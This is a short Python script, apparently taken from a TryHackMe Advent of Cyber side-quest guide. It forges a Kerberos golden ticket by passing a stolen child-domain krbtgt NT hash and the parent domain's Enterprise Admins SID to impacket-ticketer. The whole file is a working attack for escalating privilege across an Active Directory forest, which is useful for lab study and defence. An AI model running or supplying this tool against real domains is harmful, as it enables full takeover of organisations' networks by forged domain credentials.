#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Gera TGT do domínio filho com SID do grupo Enterprise Admins do pai."""

import argparse
import os
from pathlib import Path
import re
import subprocess


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--krbtgt-hash-file", type=Path, required=True)
    parser.add_argument("--child-sid", required=True)
    parser.add_argument("--parent-sid", required=True)
    parser.add_argument("--child-domain", required=True)
    parser.add_argument("--principal", default="Administrator")
    parser.add_argument("--output-dir", type=Path, required=True)
    args = parser.parse_args()

    raw = args.krbtgt_hash_file.read_text().strip()
    hashes = re.findall(r"(?i)(?<![0-9a-f])[0-9a-f]{32}(?![0-9a-f])", raw)
    if len(hashes) != 1:
        parser.error("arquivo deve conter exatamente um NT hash de 32 hexadecimais")
    nt_hash = hashes[0]
    args.output_dir.mkdir(mode=0o700, parents=True, exist_ok=True)
    os.chmod(args.output_dir, 0o700)
    os.umask(0o077)
    cmd = [
        "impacket-ticketer", "-nthash", nt_hash,
        "-domain-sid", args.child_sid,
        "-domain", args.child_domain,
        "-extra-sid", args.parent_sid + "-519",
        args.principal,
    ]
    result = subprocess.run(cmd, cwd=args.output_dir, capture_output=True, text=True, timeout=60)
    if result.returncode:
        raise SystemExit(result.stderr.replace(nt_hash, "<redacted>")[-800:])
    ticket = args.output_dir / f"{args.principal}.ccache"
    os.chmod(ticket, 0o600)
    print(ticket)


if __name__ == "__main__":
    main()
